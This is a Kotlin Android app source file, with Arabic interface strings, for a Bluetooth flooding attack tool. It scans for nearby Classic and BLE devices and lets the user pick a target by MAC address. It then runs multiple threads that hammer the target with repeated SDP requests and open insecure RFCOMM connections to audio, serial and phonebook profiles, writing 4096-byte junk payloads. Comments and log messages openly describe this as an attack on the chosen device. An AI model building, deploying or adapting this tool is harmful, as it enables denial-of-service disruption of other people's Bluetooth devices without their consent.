package com.example.btflood

import android.Manifest
import android.bluetooth.BluetoothAdapter
import android.bluetooth.BluetoothDevice
import android.bluetooth.BluetoothSocket
import android.bluetooth.le.ScanCallback
import android.bluetooth.le.ScanResult
import android.bluetooth.le.ScanSettings
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.SharedPreferences
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import java.io.OutputStream
import java.text.SimpleDateFormat
import java.util.*
import java.util.concurrent.atomic.AtomicInteger
import kotlin.concurrent.thread

class MainActivity : AppCompatActivity() {

    private lateinit var statusText: TextView
    private lateinit var logText: TextView
    private lateinit var macInput: EditText
    private lateinit var startBtn: Button
    private lateinit var stopBtn: Button
    private lateinit var scanBtn: Button
    private lateinit var stopScanBtn: Button
    private lateinit var devicesList: LinearLayout
    private lateinit var scanProgress: ProgressBar
    private lateinit var threadSeekBar: SeekBar
    private lateinit var threadCountText: TextView

    private val adapter: BluetoothAdapter? = BluetoothAdapter.getDefaultAdapter()
    private var isFlooding = false
    private var isScanning = false
    private val sdpSent = AtomicInteger(0)
    private val rfcommAttempts = AtomicInteger(0)

    private val deviceViews = mutableMapOf<String, Pair<TextView, String>>()
    private lateinit var prefs: SharedPreferences

    private val UUIDs = listOf(
        UUID.fromString("00001101-0000-1000-8000-00805F9B34FB"), // SPP
        UUID.fromString("0000111E-0000-1000-8000-00805F9B34FB"), // HFP
        UUID.fromString("0000111F-0000-1000-8000-00805F9B34FB"), // HSP
        UUID.fromString("0000110B-0000-1000-8000-00805F9B34FB"), // A2DP
        UUID.fromString("0000112F-0000-1000-8000-00805F9B34FB")  // PBAP
    )

    private val uiHandler = Handler(Looper.getMainLooper())
    private val refreshRunnable = object : Runnable {
        override fun run() {
            if (isScanning) {
                refreshDeviceBars()
                uiHandler.postDelayed(this, 1000)
            }
        }
    }

    // BLE Scan مستمر أثناء الهجوم
    private var floodBleScanning = false

    private val classicReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            if (BluetoothDevice.ACTION_FOUND == intent.action) {
                val device: BluetoothDevice? =
                    intent.getParcelableExtra(BluetoothDevice.EXTRA_DEVICE)
                val rssi = intent.getShortExtra(BluetoothDevice.EXTRA_RSSI, Short.MIN_VALUE).toInt()
                device?.let {
                    val name = try { it.name ?: "بدون اسم" } catch (e: SecurityException) { "بدون اسم" }
                    addOrUpdateDevice(it.address, name, rssi)
                }
            }
        }
    }

    private val bleCallback = object : ScanCallback() {
        override fun onScanResult(callbackType: Int, result: ScanResult?) {
            result?.device?.let {
                val name = try { it.name ?: result.scanRecord?.deviceName ?: "بدون اسم" } catch (e: SecurityException) { "بدون اسم" }
                addOrUpdateDevice(it.address, name, result.rssi)
            }
        }
    }

    // Receiver لنتيجة طلب SDP
    private val sdpReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context, intent: Intent) {
            if (BluetoothDevice.ACTION_UUID == intent.action) {
                val device: BluetoothDevice? =
                    intent.getParcelableExtra(BluetoothDevice.EXTRA_DEVICE)
                device?.let {
                    appendLog("رد الكاست على SDP (${it.address})")
                }
            }
        }
    }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        statusText = findViewById(R.id.statusText)
        logText = findViewById(R.id.logText)
        macInput = findViewById(R.id.macInput)
        startBtn = findViewById(R.id.startBtn)
        stopBtn = findViewById(R.id.stopBtn)
        scanBtn = findViewById(R.id.scanBtn)
        stopScanBtn = findViewById(R.id.stopScanBtn)
        devicesList = findViewById(R.id.devicesList)
        scanProgress = findViewById(R.id.scanProgress)
        threadSeekBar = findViewById(R.id.threadSeekBar)
        threadCountText = findViewById(R.id.threadCountText)

        prefs = getSharedPreferences("BTFloodPrefs", MODE_PRIVATE)
        macInput.setText(prefs.getString("last_mac", ""))

        requestPermissions()

        macInput.setOnFocusChangeListener { _, _ ->
            prefs.edit().putString("last_mac", macInput.text.toString()).apply()
        }

        threadSeekBar.setOnSeekBarChangeListener(object : SeekBar.OnSeekBarChangeListener {
            override fun onProgressChanged(seekBar: SeekBar?, progress: Int, fromUser: Boolean) {
                val count = progress + 1
                threadCountText.text = count.toString()
                prefs.edit().putInt("threads", count).apply()
            }
            override fun onStartTrackingTouch(seekBar: SeekBar?) {}
            override fun onStopTrackingTouch(seekBar: SeekBar?) {}
        })
        val savedThreads = prefs.getInt("threads", 5)
        threadSeekBar.progress = savedThreads - 1
        threadCountText.text = savedThreads.toString()

        scanBtn.setOnClickListener { startScan() }
        stopScanBtn.setOnClickListener { stopScan() }

        startBtn.setOnClickListener {
            val mac = macInput.text.toString().trim()
            if (mac.isEmpty()) {
                statusText.text = "الحالة: أدخل عنوان MAC أو اختار جهاز"
                return@setOnClickListener
            }
            prefs.edit().putString("last_mac", mac).apply()
            startFlood(mac)
        }

        stopBtn.setOnClickListener {
            isFlooding = false
            stopBleFloodScan()
            statusText.text = "الحالة: تم إيقاف الإغراق"
            appendLog("تم إيقاف الإغراق يدوياً")
        }
    }

    private fun requestPermissions() {
        val perms = mutableListOf<String>()
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            perms.add(Manifest.permission.BLUETOOTH_SCAN)
            perms.add(Manifest.permission.BLUETOOTH_CONNECT)
        } else {
            perms.add(Manifest.permission.ACCESS_FINE_LOCATION)
        }
        ActivityCompat.requestPermissions(this, perms.toTypedArray(), 1)
    }

    private fun appendLog(msg: String) {
        val time = SimpleDateFormat("HH:mm:ss", Locale.getDefault()).format(Date())
        runOnUiThread {
            logText.append("\n[$time] $msg")
            val text = logText.text.toString()
            if (text.length > 4000) {
                logText.text = text.substring(text.length - 3000)
            }
        }
    }

    private fun rssiBars(rssi: Int): String {
        return when {
            rssi >= -50 -> "📶▂▄▆█"
            rssi >= -65 -> "📶▂▄▆░"
            rssi >= -80 -> "📶▂▄░░"
            rssi >= -90 -> "📶▂░░░"
            else -> "📶░░░░"
        }
    }

    private fun rssiColor(rssi: Int): Int {
        return when {
            rssi >= -50 -> 0xFF2E7D32.toInt()
            rssi >= -65 -> 0xFF1565C0.toInt()
            rssi >= -80 -> 0xFFF9A825.toInt()
            else -> 0xFFC62828.toInt()
        }
    }

    private fun addOrUpdateDevice(mac: String, name: String, rssi: Int) {
        val bars = rssiBars(rssi)
        val displayText = "$bars  $name\n        $mac  ($rssi dBm)"

        runOnUiThread {
            if (deviceViews.containsKey(mac)) {
                val tv = deviceViews[mac]!!.first
                tv.text = displayText
                tv.setTextColor(rssiColor(rssi))
                tv.tag = rssi
            } else {
                val tv = TextView(this)
                tv.text = displayText
                tv.textSize = 14f
                tv.setTextColor(rssiColor(rssi))
                tv.setPadding(16, 16, 16, 16)
                tv.setBackgroundColor(0xFFE3F2FD.toInt())
                tv.tag = rssi
                val params = LinearLayout.LayoutParams(
                    LinearLayout.LayoutParams.MATCH_PARENT,
                    LinearLayout.LayoutParams.WRAP_CONTENT
                )
                params.setMargins(0, 4, 0, 4)
                tv.layoutParams = params
                tv.setOnClickListener {
                    macInput.setText(mac)
                    prefs.edit().putString("last_mac", mac).apply()
                    statusText.text = "الحالة: تم اختيار $name"
                    if (isScanning) stopScan()
                }
                devicesList.addView(tv)
                deviceViews[mac] = Pair(tv, name)
            }
        }
    }

    private fun refreshDeviceBars() {
        runOnUiThread {
            for ((_, pair) in deviceViews) {
                val tv = pair.first
                val rssi = tv.tag as? Int ?: continue
                tv.setTextColor(rssiColor(rssi))
            }
        }
    }

    private fun startScan() {
        if (adapter == null) {
            statusText.text = "الحالة: البلوتوث غير متاح"
            return
        }
        if (isScanning) return
        if (adapter.isDiscovering) adapter.cancelDiscovery()

        deviceViews.clear()
        devicesList.removeAllViews()
        isScanning = true
        scanProgress.visibility = android.view.View.VISIBLE
        scanProgress.progress = 0
        stopScanBtn.isEnabled = true
        statusText.text = "الحالة: جاري البحث..."
        appendLog("بدء البحث (Classic + BLE + المقترنة)")

        try {
            adapter.bondedDevices?.forEach { d ->
                val name = try { d.name ?: "بدون اسم" } catch (e: SecurityException) { "بدون اسم" }
                addOrUpdateDevice(d.address, "$name (مقترن)", -70)
            }
        } catch (e: SecurityException) {}

        registerReceiver(classicReceiver, IntentFilter(BluetoothDevice.ACTION_FOUND))
        adapter.startDiscovery()

        try {
            val scanner = adapter.bluetoothLeScanner
            val settings = ScanSettings.Builder()
                .setScanMode(ScanSettings.SCAN_MODE_LOW_LATENCY)
                .build()
            scanner?.startScan(null, settings, bleCallback)
        } catch (e: Exception) {
            appendLog("BLE scan غير متاح: ${e.message}")
        }

        uiHandler.post(refreshRunnable)

        thread {
            for (i in 1..100) {
                if (!isScanning) break
                Thread.sleep(150)
                runOnUiThread { scanProgress.progress = i }
            }
            runOnUiThread {
                if (isScanning) stopScan()
            }
        }
    }

    private fun stopScan() {
        if (!isScanning) return
        isScanning = false
        try { unregisterReceiver(classicReceiver) } catch (e: Exception) {}
        try { adapter?.bluetoothLeScanner?.stopScan(bleCallback) } catch (e: Exception) {}
        adapter?.cancelDiscovery()
        scanProgress.visibility = android.view.View.GONE
        stopScanBtn.isEnabled = false
        statusText.text = "الحالة: تم إيقاف البحث (${deviceViews.size} جهاز)"
        appendLog("انتهى البحث، عدد الأجهزة: ${deviceViews.size}")
    }

    private fun startBleFloodScan() {
        if (floodBleScanning) return
        try {
            val scanner = adapter?.bluetoothLeScanner ?: return
            val settings = ScanSettings.Builder()
                .setScanMode(ScanSettings.SCAN_MODE_LOW_LATENCY)
                .build()
            scanner.startScan(null, settings, bleCallback)
            floodBleScanning = true
        } catch (e: Exception) {
            appendLog("BLE Flood Scan فشل: ${e.message}")
        }
    }

    private fun stopBleFloodScan() {
        if (!floodBleScanning) return
        try { adapter?.bluetoothLeScanner?.stopScan(bleCallback) } catch (e: Exception) {}
        floodBleScanning = false
    }

    private fun startFlood(mac: String) {
        if (isFlooding) return
        val device: BluetoothDevice? = try {
            adapter?.getRemoteDevice(mac)
        } catch (e: IllegalArgumentException) {
            statusText.text = "الحالة: عنوان MAC غير صحيح"
            return
        }
        if (device == null) {
            statusText.text = "الحالة: البلوتوث غير متاح"
            return
        }

        isFlooding = true
        sdpSent.set(0)
        rfcommAttempts.set(0)
        startBtn.isEnabled = false
        stopBtn.isEnabled = true
        statusText.text = "الحالة: جاري الإغراق..."
        appendLog("بدء هجوم SDP + BLE + RFCOMM على $mac")
        adapter?.cancelDiscovery()

        // 1) تشغيل BLE Scan مستمر أثناء الهجوم
        startBleFloodScan()

        // 2) تسجيل مستقبل ردود SDP
        try {
            registerReceiver(sdpReceiver, IntentFilter(BluetoothDevice.ACTION_UUID))
        } catch (e: Exception) {}

        val threadCount = threadSeekBar.progress + 1

        // 3) Threads: SDP Flood + RFCOMM خفيف
        for (i in 0 until threadCount) {
            val uuid = UUIDs[i % UUIDs.size]
            thread {
                var socket: BluetoothSocket? = null
                var loopCount = 0

                while (isFlooding) {
                    loopCount++

                    // (أ) طلب SDP (الكاست مضطر يرد)
                    try {
                        device.fetchUuidsWithSdp()
                        sdpSent.incrementAndGet()
                    } catch (e: Exception) {}

                    // (ب) محاولة RFCOMM خفيفة كل 5 دورات
                    if (loopCount % 5 == 0) {
                        try {
                            socket = device.createInsecureRfcommSocketToServiceRecord(uuid)
                            socket.connect()
                            rfcommAttempts.incrementAndGet()

                            val output: OutputStream = socket.outputStream
                            val payload = ByteArray(4096) { 0x41 }

                            var localCount = 0
                            while (isFlooding && localCount < 20) {
                                output.write(payload)
                                output.flush()
                                localCount++
                                rfcommAttempts.incrementAndGet()
                            }
                            try { socket.close() } catch (e: Exception) {}
                        } catch (e: Exception) {
                            try { socket?.close() } catch (e2: Exception) {}
                        }
                    }

                    if (loopCount % 20 == 0) {
                        val sdp = sdpSent.get()
                        val rf = rfcommAttempts.get()
                        runOnUiThread {
                            statusText.text = "الحالة: جاري الإغراق... (SDP: $sdp | RFCOMM: $rf)"
                        }
                        appendLog("Thread $i -> SDP: $sdp | RFCOMM: $rf")
                    }

                    try { Thread.sleep(50) } catch (e: Exception) {}
                }
            }
        }
    }

    override fun onDestroy() {
        super.onDestroy()
        isFlooding = false
        isScanning = false
        stopBleFloodScan()
        uiHandler.removeCallbacks(refreshRunnable)
        try { unregisterReceiver(classicReceiver) } catch (e: Exception) {}
        try { unregisterReceiver(sdpReceiver) } catch (e: Exception) {}
        try { adapter?.bluetoothLeScanner?.stopScan(bleCallback) } catch (e: Exception) {}
        adapter?.cancelDiscovery()
    }
}
